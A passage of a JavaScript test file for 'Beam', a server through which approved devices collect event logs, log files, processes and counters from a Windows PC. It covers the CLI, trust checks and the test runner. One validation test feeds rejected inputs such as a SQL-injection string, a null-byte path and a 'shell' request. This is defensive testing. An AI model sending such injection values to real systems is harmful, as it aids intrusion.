    let req = await answerNext(() => ({ data: { log: 'System', events: [{ at: 1, level: 'error', source: 'disk', id: 7, message: SECRET }] } }));
    r = await asked;
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(req.params, { log: 'System', since: 60, level: 'warning', max: 200 }, 'the defaults');
    assert.deepEqual(pick(req.by, ['id', 'name']), { id: 'colcli00141', name: 'beam-cli' });
    assert.equal(r.json.what, 'events');
    assert.deepEqual(r.json.pc, { id: 'colpc000141', name: 'Shop PC' });
    assert.equal(r.json.events[0].message, SECRET);
    assert.ok(r.json.at > 0);
    assert.ok(await logged(/beam-cli collected events from Shop PC/));
    assert.ok(!s.out.includes('zebra-quartz'), 'never what came back');
    asked = ask(cli, 'colpc000141', { what: 'file', folder: 'App logs', path: 'today/app.log', tail: 50 });
    req = await answerNext(() => ({ data: { text: 'a\nb\n', size: 4 } }));
    assert.deepEqual(req.params, { folder: 'App logs', path: 'today/app.log', tail: 50 });
    assert.equal((await asked).json.text, 'a\nb\n');
    asked = ask(cli, 'colpc000141', { what: 'events', log: 'Microsoft-Windows-Windows Defender/Operational', since: 1440, level: 'all', source: 'Service Control Manager', event: 7036, max: 1000 });
    req = await answerNext(() => ({ data: { events: [] } }));
    assert.deepEqual(req.params, { log: 'Microsoft-Windows-Windows Defender/Operational', since: 1440, level: 'all', source: 'Service Control Manager', event: 7036, max: 1000 });
    assert.equal((await asked).status, 200);

    // The PC's own refusal (its reason kept, its words with its name); silence; an answer to someone else's request.
    asked = ask(cli, 'colpc000141', { what: 'file', folder: 'Nope', path: 'x.log' });
    await answerNext(() => ({ error: 'there’s no log folder named Nope', reason: 'not-found' }));
    r = await asked;
    assert.deepEqual([r.status, r.json.reason, r.json.error], [409, 'not-found', 'Shop PC: there’s no log folder named Nope']);
    asked = ask(cli, 'colpc000141', { what: 'processes', name: 'node' });
    req = await answerNext(() => null);
    assert.deepEqual(req.params, { name: 'node' });
    r = await asked;
    assert.deepEqual([r.status, r.json.reason], [409, 'no-answer']);
    assert.equal((await s.req('POST', '/api/devices/me/collect', { headers: json(pcH), body: JSON.stringify({ id: req.id, data: {} }) })).status, 404, 'too late');
    asked = ask(cli, 'colpc000141', { what: 'services' });
    req = await answerNext(() => null);
    assert.equal((await s.req('POST', '/api/devices/me/collect', { headers: json(oldH), body: JSON.stringify({ id: req.id, data: { services: [] } }) })).status, 404, 'only the PC asked');
    assert.equal((await s.req('POST', '/api/devices/me/collect', { headers: json(pcH), body: JSON.stringify({ id: req.id, data: { services: [] } }) })).status, 204);
    assert.equal((await asked).status, 200);

    // Fields checked before anything goes to the PC.
    for (const bad of [{ what: 'shell' }, { what: 'events', level: 'loud' }, { what: 'events', since: 0 }, { what: 'events', max: 5000 },
      { what: 'events', source: "x' or '1'='1" }, { what: 'events', log: 'System<x>' }, { what: 'files' }, { what: 'file', folder: 'App logs' },
      { what: 'file', folder: 'App logs', path: 'a\u0000b' }, { what: 'file', folder: 'App logs', path: 'a.log', tail: 0 }]) {
      assert.equal((r = await ask(cli, 'colpc000141', bad)).status, 400, JSON.stringify(bad) + ' ' + r.body);
    }

    // Not from a sign-in that isn't approved.
    assert.equal((await s.req('PUT', '/api/devices/colcli00141/trust', { headers: json(admin), body: '{"trusted":false}' })).status, 200);
    r = await ask(cli, 'colpc000141', { what: 'system' });
    assert.deepEqual([r.status, r.json.reason], [403, 'trusted']);
    assert.equal(pc.events.filter(e => e.event === 'collect-request').length, answered.size, 'nothing more went to the PC');

    // Turned off at the PC.
    assert.equal(await status(pcH, { collect: false }), 204);
    assert.ok(await logged(/Shop PC no longer lets devices collect its logs/));
    assert.deepEqual([(r = await ask(admin, 'colpc000141', { what: 'system' })).status, r.json.reason], [409, 'off']);
    pc.close();
  } finally { await s.stop(); }
});

test('1.41 CLI (Beam for Linux 1.8): beam collect <PC> events|files|file|processes|system|beam-log: the PC by name or its start, the fields from the options, the answer printed (the file to standard output), --json, an ambiguous name, a PC where it is off', async () => {
  const s = await startServer('collect141cli', 8798);
  let stop = false;
  try {
    const K = s.key;
    const pcH = app(K, 'clipc000141', 'Shop PC', 'windows', { 'X-Beam-App-Version': '1.32.0', ...from('100.64.41.12') });
    const lapH = app(K, 'clilap00141', 'Shop Laptop', 'windows', { 'X-Beam-App-Version': '1.32.0', ...from('100.64.41.13') });
    for (const h of [pcH, lapH]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.equal((await s.req('PUT', '/api/devices/me/status', { headers: json(pcH), body: '{"collect":true}' })).status, 204);
    const pc = await openEvents(s.port, pcH);
    const asked = [];
    const answer = async e => {
      if (e.event === 'log-request') return s.req('POST', '/api/devices/me/log', { headers: json(pcH), body: JSON.stringify({ id: e.data.id, name: 'beam.log', text: 'one\ntwo\nthree\n' }) });
      const d = e.data;
      asked.push({ what: d.what, params: d.params });
      const data = {
        events: { log: d.params.log, since: d.params.since, level: d.params.level, events: [{ at: Date.UTC(2026, 10, 23, 12, 0, 5), level: 'error', source: 'disk', id: 7, message: 'The device has a bad block.\r\nSecond line.' }] },
        file: { folder: d.params.folder, path: d.params.path, size: 2_000_000, modified: Date.now(), text: 'last line 1\nlast line 2\n', lines: 2, cut: true },
        processes: { processes: [{ name: 'node', pid: 4242, memory: 50_000_000, cpu: 12.5, started: Date.now(), path: 'C:\\Program Files\\nodejs\\node.exe' }] },
        system: { computer: 'SHOP-PC', user: 'robin', os: { name: 'Windows 11 Pro', version: '24H2', build: '26100.1' }, bootedAt: Date.now() - 3600e3, memory: { total: 16e9, free: 8e9 }, disks: [{ name: 'C:', total: 500e9, free: 100e9 }], beam: '1.32.0' },
      }[d.what];
      return s.req('POST', '/api/devices/me/collect', { headers: json(pcH), body: JSON.stringify({ id: d.id, data }) });
    };
    (async () => {
      const done = new Set();
      while (!stop) {
        const e = pc.events.find(x => (x.event === 'collect-request' || x.event === 'log-request') && !done.has(x.data.id));
        if (e) { done.add(e.data.id); await answer(e); } else await sleep(25);
      }
    })();
    const home = homeDir('collect141cli');
    const env = { BEAM_URL: `http://127.0.0.1:${s.port}`, BEAM_KEY: K };
    let r = await cli(['collect', 'shop pc', 'events', '--since', '2h', '--level', 'error'], { home, env });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(asked.at(-1), { what: 'events', params: { log: 'System', since: 120, level: 'error', max: 200 } });
    assert.match(r.out, /Shop PC · System · error and worse · the last 120 min · 1 event, newest first/);
    assert.match(r.out, /\d{4}-\d\d-\d\d \d\d:\d\d:05 {2}error {4}disk \(7\) {2}The device has a bad block\.\n {6}Second line\./);
    r = await cli(['collect', 'Shop P', 'file', 'App logs/today/app.log', '--tail', '50'], { home, env });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(asked.at(-1), { what: 'file', params: { folder: 'App logs', path: 'today/app.log', tail: 50 } });
    assert.match(r.out, /Shop PC · App logs\/today\/app\.log · 1\.9 MB, changed .+ · its last 2 lines/);
    assert.match(r.out, /last line 1\nlast line 2\n/);
    r = await cli(['collect', 'clipc000141', 'processes', '--name', 'node', '--json'], { home, env });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(asked.at(-1), { what: 'processes', params: { name: 'node' } });
    const parsed = JSON.parse(r.out);
    assert.deepEqual([parsed.what, parsed.pc.name, parsed.processes[0].pid], ['processes', 'Shop PC', 4242]);
    r = await cli(['collect', 'shop pc', 'system'], { home, env });
    assert.match(r.out, /Shop PC \(SHOP-PC\), signed in: robin\nWindows: Windows 11 Pro, 24H2, build 26100\.1/);
    r = await cli(['collect', 'shop pc', 'beam-log', '--tail', '2'], { home, env });
    assert.equal(r.code, 0, r.out);
    assert.equal(r.out, 'two\nthree\n');
    r = await cli(['collect', 'shop', 'system'], { home, env });
    assert.notEqual(r.code, 0);
    assert.match(r.out, /"shop" could be Shop PC, Shop Laptop: say which/);
    r = await cli(['collect', 'shop laptop', 'system'], { home, env });
    assert.notEqual(r.code, 0);
    assert.match(r.out, /Collecting is off on Shop Laptop/);
    r = await cli(['collect', 'shop pc', 'events', '--since', 'yesterday'], { home, env });
    assert.match(r.out, /--since takes minutes, or a time like 30m, 2h or 3d/);
    r = await cli(['collect', 'shop pc', 'shell'], { home, env });
    assert.match(r.out, /beam collect takes events, folders, files, file, pull, processes, services, counters, system, beam-log/);
    pc.close();
  } finally {
    stop = true;
    await s.stop();
  }
});

test('1.42 collect’s second round: processes’ sample, file’s grep/max/since/after/gunzip, pull’s offset and length, counters’ paths and sample: checked and passed on; a sample’s seconds added to the wait', async () => {
  const s = await startServer('collect142', 8799);
  let stop = false;
  let answering = null;
  try {
    const K = s.key;
    const pcH = app(K, 'col2pc00142', 'Shop PC', 'windows', { 'X-Beam-App-Version': '1.35.0', ...from('100.64.42.2') });
    const asker = app(K, 'col2ask0142', 'Robin Phone', 'android', from('100.64.42.1'));
    for (const h of [pcH, asker]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.equal((await s.req('PUT', '/api/devices/me/status', { headers: json(pcH), body: '{"collect":true}' })).status, 204);
    const pc = await openEvents(s.port, pcH);
    await waitFor(async () => (await s.req('GET', '/api/devices', { headers: asker })).json.devices.find(d => d.id === 'col2pc00142')?.online, 5000);
    const seen = [];
    let delay = 0;
    answering = (async () => {
      const done = new Set();
      while (!stop) {
        const e = pc.events.find(x => x.event === 'collect-request' && !done.has(x.data.id));
        if (!e) { await sleep(25); continue; }
        done.add(e.data.id);
        seen.push(e.data);
        if (delay) await sleep(delay);
        await s.req('POST', '/api/devices/me/collect', { headers: json(pcH), body: JSON.stringify({ id: e.data.id, data: { ok: true, tz: { name: 'Eastern Standard Time', offset: -300 } } }) });
      }
    })().catch(() => {});
    const ask = body => s.req('POST', '/api/devices/col2pc00142/collect', { headers: json(asker), body: JSON.stringify(body) });
    let r = await ask({ what: 'processes', name: 'node', sample: 3 });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(seen.at(-1).params, { name: 'node', sample: 3 });
    assert.deepEqual(r.json.tz, { name: 'Eastern Standard Time', offset: -300 }, 'the PC’s time zone passed on');
    r = await ask({ what: 'file', folder: 'App logs', path: 'a.log', grep: 'error|warn', max: 50, since: 120, after: 1024, gunzip: true });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(seen.at(-1).params, { folder: 'App logs', path: 'a.log', grep: 'error|warn', tail: 50, since: 120, after: 1024, gunzip: true });
    r = await ask({ what: 'file', folder: 'App logs', path: 'a.log', grep: 'x' });
    assert.equal(seen.at(-1).params.tail, 1000, 'a grep keeps up to 1000 lines unless told');
    r = await ask({ what: 'pull', folder: 'App logs', path: 'big.csv' });
    assert.deepEqual(seen.at(-1).params, { folder: 'App logs', path: 'big.csv', offset: 0, length: 2 * 1024 * 1024 });
    r = await ask({ what: 'pull', folder: 'App logs', path: 'big.csv', offset: 2097152, length: 1000 });
    assert.deepEqual(seen.at(-1).params, { folder: 'App logs', path: 'big.csv', offset: 2097152, length: 1000 });
    r = await ask({ what: 'counters', paths: ['\\Memory\\Available MBytes', '\\GPU Engine(*)\\Utilization Percentage'], sample: 2 });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(seen.at(-1).params, { paths: ['\\Memory\\Available MBytes', '\\GPU Engine(*)\\Utilization Percentage'], sample: 2 });
    for (const bad of [{ what: 'processes', sample: 0 }, { what: 'processes', sample: 61 }, { what: 'file', folder: 'A', path: 'a', grep: 'x'.repeat(301) },
      { what: 'file', folder: 'A', path: 'a', since: 0 }, { what: 'file', folder: 'A', path: 'a', after: -1 }, { what: 'file', folder: 'A', path: 'a', gunzip: 'yes' },
      { what: 'pull', folder: 'A' }, { what: 'pull', folder: 'A', path: 'a', length: 3 * 1024 * 1024 }, { what: 'counters' }, { what: 'counters', paths: [] },
      { what: 'counters', paths: ['Memory\\Available MBytes'] }, { what: 'counters', paths: Array(21).fill('\\Memory\\Available MBytes') }, { what: 'counters', paths: ['\\Memory\\A'], sample: 11 }]) {
      assert.equal((r = await ask(bad)).status, 400, JSON.stringify(bad).slice(0, 120) + ' ' + r.body);
    }
    // A sample's seconds are waited for on top of the usual (4 s in tests): a 3 s sample answered after 5 s is fine
    delay = 5000;
    const t0 = Date.now();
    r = await ask({ what: 'processes', sample: 3 });
    assert.equal(r.status, 200, `a sampled request waits longer (${r.status} after ${Date.now() - t0} ms)`);
    r = await ask({ what: 'processes' });
    assert.deepEqual([r.status, r.json.reason], [409, 'no-answer'], 'without a sample, the usual wait');
    delay = 0;
    pc.close();
  } finally {
    stop = true;
    await answering; // its late answer (the one not waited for) reaches a server still running
    await s.stop();
  }
});

test('1.42.1 this server’s own PC while its Beam app is away: on (host, pcOn: since it started, nobody signed in); a sign-in there read again; gone once its app connects; not for another PC', async () => {
  let s = await startServer('ownpc1421', 8796);
  const K = s.key;
  const own = app(K, 'hostpc01421', 'Office PC', 'windows'); // (from this machine: the server's own PC)
  const other = app(K, 'shoppc01421', 'Shop Desktop', 'windows', from('100.64.42.31'));
  for (const hd of [own, other]) assert.equal((await s.req('GET', '/api/me', { headers: hd })).status, 200);
  await waitFor(() => { try { return Object.keys(JSON.parse(fs.readFileSync(path.join(s.data, 'devices.json'), 'utf8'))).length === 2; } catch { return false; } });
  await s.stop();
  const lost = Date.now() - 10 * 60e3;
  const ownFile = path.join(TMP, 'ownpc1421-own.json');
  fs.writeFileSync(ownFile, JSON.stringify([started(lost), unclean(lost + 3000), lastAlive(lost + 9000, lost - 15e3)]));
  s = await startServer('ownpc1421', 8796, { keep: true, env: { BEAM_TEST_OWN_EVENTS: ownFile } });
  try {
    const list = async () => (await s.req('GET', '/api/devices', { headers: other })).json.devices;
    let d = await waitFor(async () => { const x = (await list()).find(v => v.id === 'hostpc01421'); return x?.pcOn?.since && x; });
    assert.equal(d.host, true);
    assert.equal(d.online, false);
    assert.deepEqual(d.pcOn, { since: lost, signedIn: false }, 'on since it started, nobody signed in');
    const shop = (await list()).find(v => v.id === 'shoppc01421');
    assert.ok(!('host' in shop) && !('pcOn' in shop), 'not for another PC');
    // someone signs in there (its Beam app doesn't start): read again while the app is away
    fs.writeFileSync(ownFile, JSON.stringify([started(lost), unclean(lost + 3000), lastAlive(lost + 9000, lost - 15e3), signedIn(lost + 5 * 60e3)]));
    d = await waitFor(async () => { const x = (await list()).find(v => v.id === 'hostpc01421'); return x?.pcOn?.signedIn === true && x; }, 8000);
    assert.equal(d.pcOn.since, lost);
    // its Beam app connects: online, still the server's PC, no pcOn
    const pc = await openEvents(s.port, own);
    d = await waitFor(async () => { const x = (await list()).find(v => v.id === 'hostpc01421'); return x?.online && x; });
    assert.equal(d.host, true);
    assert.ok(!('pcOn' in d));
    pc.close();
  } finally { await s.stop(); }
});

test('1.42 an app that connects while a file is on its way to it hears of it (a PC that reconnected just as it began saves it while it arrives); not a file for another device, nor one cancelled', async () => {
  const s = await startServer('uploadsconnect142', 8797);
  try {
    const K = s.key;
    const phone = app(K, 'upc142phone', 'Robin Phone', 'android', from('100.64.42.21'));
    const pcH = app(K, 'upc142pc001', 'Shop PC', 'windows', from('100.64.42.22'));
    const otherH = app(K, 'upc142pc002', 'Den PC', 'windows', from('100.64.42.23'));
    for (const h of [phone, pcH, otherH]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const mine = await post(s, '/api/uploads', { name: 'big.bin', size: 50_000_000, to: ['upc142pc001'] }, phone);
    const theirs = await post(s, '/api/uploads', { name: 'den.bin', size: 50_000_000, to: ['upc142pc002'] }, phone);
    const gone = await post(s, '/api/uploads', { name: 'gone.bin', size: 50_000_000, to: ['upc142pc001'] }, phone);
    assert.equal((await s.req('DELETE', `/api/uploads/${gone.json.id}`, { headers: phone })).status, 204);
    const part = await s.req('PUT', `/api/uploads/${mine.json.id}?offset=0`, { headers: { ...phone, 'Content-Type': 'application/octet-stream' }, body: Buffer.alloc(1000, 7) });
    assert.ok(part.status < 300, `the first 1000 bytes (${part.status} ${part.body})`);
    const pc = await openEvents(s.port, pcH);
    const got = await pc.wait('upload', d => d.id === mine.json.id);
    assert.ok(got, 'the upload that began before it connected');
    assert.equal(got.data.name, 'big.bin');
    assert.equal(got.data.size, 50_000_000);
    assert.equal(got.data.offset, 1000, 'as far as it has come');
    await sleep(200);
    assert.ok(!pc.events.some(e => e.event === 'upload' && (e.data.id === theirs.json.id || e.data.id === gone.json.id)), 'not one for another device, nor one cancelled');
    pc.close();
  } finally { await s.stop(); }
});

test('1.42 CLI (Beam for Linux 1.9): processes --sample (CPU %, parent, threads, version, --type), pull (in pieces, its SHA-256 checked; a file that changed refused), counters gpu (per process), file --grep/--after (where to go on from), --utc and the PC’s offset, status’s own version', async () => {
  const s = await startServer('collect142cli', 8798);
  let stop = false;
  try {
    const K = s.key;
    const pcH = app(K, 'cli2pc00142', 'Shop PC', 'windows', { 'X-Beam-App-Version': '1.35.0', ...from('100.64.42.12') });
    assert.equal((await s.req('GET', '/api/me', { headers: pcH })).status, 200);
    assert.equal((await s.req('PUT', '/api/devices/me/status', { headers: json(pcH), body: '{"collect":true}' })).status, 204);
    const pc = await openEvents(s.port, pcH);
    const asked = [];
    const blob = crypto.randomBytes(5 * 1024 * 1024 + 123);
    const sha = b => crypto.createHash('sha256').update(b).digest('hex');
    let shaGiven = sha(blob);
    const tz = { name: 'Eastern Standard Time', offset: -300 };
    const answer = d => {
      asked.push({ what: d.what, params: d.params });
      if (d.what === 'processes') return { sample: 30, threads: 8, processes: [
        { name: 'ProtectPanes', pid: 14228, parent: 9000, threads: 41, memory: 315e6, workingSet: 400e6, cpu: 9000, cpuPercent: 138.3, path: 'C:\\Apps\\ProtectPanes.exe', version: '1.4.14', flags: ['--type=gpu-process', '--enable-features'] },
        { name: 'ProtectPanes', pid: 9000, parent: 1, threads: 60, memory: 120e6, workingSet: 150e6, cpu: 100, cpuPercent: 2.5, path: 'C:\\Apps\\ProtectPanes.exe', version: '1.4.14' }] };
      if (d.what === 'pull') {
        const off = d.params.offset, piece = blob.subarray(off, off + d.params.length);
        return { size: blob.length, modified: Date.now(), offset: off, data: piece.toString('base64'), length: piece.length, ...(off === 0 && { sha256: shaGiven }) };
      }
      if (d.what === 'counters') return { sample: 1, counters: [
        { path: d.params.paths[0], values: [{ instance: 'pid_14228_luid_0x1_phys_0', pid: 14228, process: 'ProtectPanes', value: 600e6 }, { instance: 'pid_3436_luid_0x1_phys_0', pid: 3436, process: 'edvrclient', value: 200e6 }] },
        { path: d.params.paths[1], values: [] },
        { path: d.params.paths[2], values: [{ instance: 'pid_14228_luid_0x1_phys_0_eng_0_engtype_3D', pid: 14228, process: 'ProtectPanes', value: 30 }, { instance: 'pid_14228_luid_0x1_phys_0_eng_1_engtype_VideoDecode', pid: 14228, process: 'ProtectPanes', value: 25 }] }] };
      if (d.what === 'file') return { folder: d.params.folder, path: d.params.path, size: 4000, modified: Date.UTC(2026, 10, 23, 18, 0, 0), text: 'error one\nerror two\n', lines: 2, matched: 2, read: 80, cut: false, end: 4000 };
      if (d.what === 'events') return { log: 'System', since: 60, level: 'warning', events: [{ at: Date.UTC(2026, 10, 23, 18, 15, 1), level: 'error', source: 'disk', id: 7, message: 'bad block' }] };
      return {};
    };
    (async () => {
      const done = new Set();
      while (!stop) {
        const e = pc.events.find(x => x.event === 'collect-request' && !done.has(x.data.id));
        if (!e) { await sleep(20); continue; }
        done.add(e.data.id);
        await s.req('POST', '/api/devices/me/collect', { headers: json(pcH), body: JSON.stringify({ id: e.data.id, data: { ...answer(e.data), tz } }) });
      }
    })().catch(() => {}); // (stopped with the server)
    const home = homeDir('collect142cli');
    const env = { BEAM_URL: `http://127.0.0.1:${s.port}`, BEAM_KEY: K };
    let r = await cli(['collect', 'shop pc', 'processes', '--sample', '30s'], { home, env });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(asked.at(-1).params, { sample: 30 });
    assert.match(r.out, /Shop PC \(UTC-05:00\) · 2 processes, CPU over 30 s as % of one core \(8 threads: 800% in all\)/);
    assert.match(r.out, /ProtectPanes\s+14228\s+9000\s+138\.3%\s+\S+ MB\s+\S+ MB\s+41\s+1\.4\.14\s+gpu-process\s+C:\\Apps\\ProtectPanes\.exe/);
    // pull: three pieces, the SHA-256 checked, written whole
    const into = path.join(TMP, 'collect142-pull');
    r = await cli(['collect', 'shop pc', 'pull', 'HW Blackbox/programs_2026-11-23.csv', into], { home, env, timeout: 120000 });
    assert.equal(r.code, 0, r.out);
    const pulls = asked.filter(a => a.what === 'pull');
    assert.deepEqual(pulls.map(a => a.params.offset), [0, 2097152, 4194304]);
    const saved = path.join(into, 'programs_2026-11-23.csv');
    assert.equal(sha(fs.readFileSync(saved)), sha(blob), 'every byte as on the PC');
    assert.match(r.out, /Shop PC \(UTC-05:00\) · HW Blackbox\/programs_2026-11-23\.csv · 5\.0 MB, SHA-256 checked/);
    shaGiven = '0'.repeat(64); // the file changed between its SHA-256 and its pieces
    r = await cli(['collect', 'shop pc', 'pull', 'HW Blackbox/programs_2026-11-23.csv', into], { home, env, timeout: 120000 });
    assert.notEqual(r.code, 0);
    assert.match(r.out, /changed while it was being pulled/);
    assert.deepEqual(fs.readdirSync(into), ['programs_2026-11-23.csv'], 'no second copy, no part file left');
    // counters: the gpu set, per process
    r = await cli(['collect', 'shop pc', 'counters', 'gpu', '--sample', '2'], { home, env });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(asked.at(-1).params, { paths: ['\\GPU Process Memory(*)\\Dedicated Usage', '\\GPU Process Memory(*)\\Shared Usage', '\\GPU Engine(*)\\Utilization Percentage'], sample: 2 });
    assert.match(r.out, /\\GPU Process Memory\(\*\)\\Dedicated Usage · per process, the most first\n {2}ProtectPanes \(14228\)\s+572 MB\n {2}edvrclient \(3436\)\s+191 MB/);
    assert.match(r.out, /\\GPU Engine\(\*\)\\Utilization Percentage · per process, the most first\n {2}ProtectPanes \(14228\)\s+55%/);
    // file --grep --after: where to go on from
    r = await cli(['collect', 'shop pc', 'file', 'App logs/app.log', '--grep', 'error', '--after', '1000', '--since', '2h'], { home, env });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(asked.at(-1).params, { folder: 'App logs', path: 'app.log', grep: 'error', after: 1000, since: 120, tail: 1000 });
    assert.match(r.out, /2 of 80 lines picked · next: --after 4000/);
    assert.match(r.out, /error one\nerror two\n/);
    // --utc: the times in UTC
    r = await cli(['collect', 'shop pc', 'events', '--utc'], { home, env });
    assert.match(r.out, /Shop PC \(UTC-05:00; times below in UTC\) · System/);
    assert.match(r.out, /2026-11-23 18:15:01Z {2}error/);
    // status: this command's own version, apart from the server's
    r = await cli(['status'], { home, env });
    assert.match(r.out, /This command: beam \d+\.\d+\.\d+ \(its version is its own, apart from the server's\)/);
    pc.close();
  } finally {
    stop = true;
    await s.stop();
  }
});

// ---------------------------------------------------------------- runner

(async () => {
  const filters = process.argv.slice(2).map(s => s.toLowerCase());
  const chosen = tests.filter(t => !filters.length || filters.some(f => t.name.toLowerCase().includes(f)));
  let failed = 0;
  const started = Date.now();
  for (const t of chosen) {
    const t0 = Date.now();
    try {
      await t.fn();
      console.log(`ok    ${t.name} (${Date.now() - t0} ms)`);
    } catch (err) {
      failed++;
      console.log(`FAIL  ${t.name}\n      ${String(err.stack || err).split('\n').slice(0, 6).join('\n      ')}`);
      // (in GitHub Actions also an annotation: on the run's page and through the API, without the logs' sign-in)
      if (process.env.GITHUB_ACTIONS === 'true') {
        const data = s => String(s).replace(/%/g, '%25').replace(/\r/g, '%0D').replace(/\n/g, '%0A');
        const prop = s => data(s).replace(/:/g, '%3A').replace(/,/g, '%2C');
        console.log(`::error title=${prop(t.name.slice(0, 200))}::${data(String(err.stack || err).split('\n').slice(0, 8).join('\n'))}`);
      }
    }
    for (const c of children) try { c.kill(); } catch {}
  }
  console.log(`\n${chosen.length - failed} passed, ${failed} failed (${Math.round((Date.now() - started) / 1000)} s)`);
  fs.rmSync(TMP, { recursive: true, force: true });
  process.exit(failed ? 1 : 0);
})();
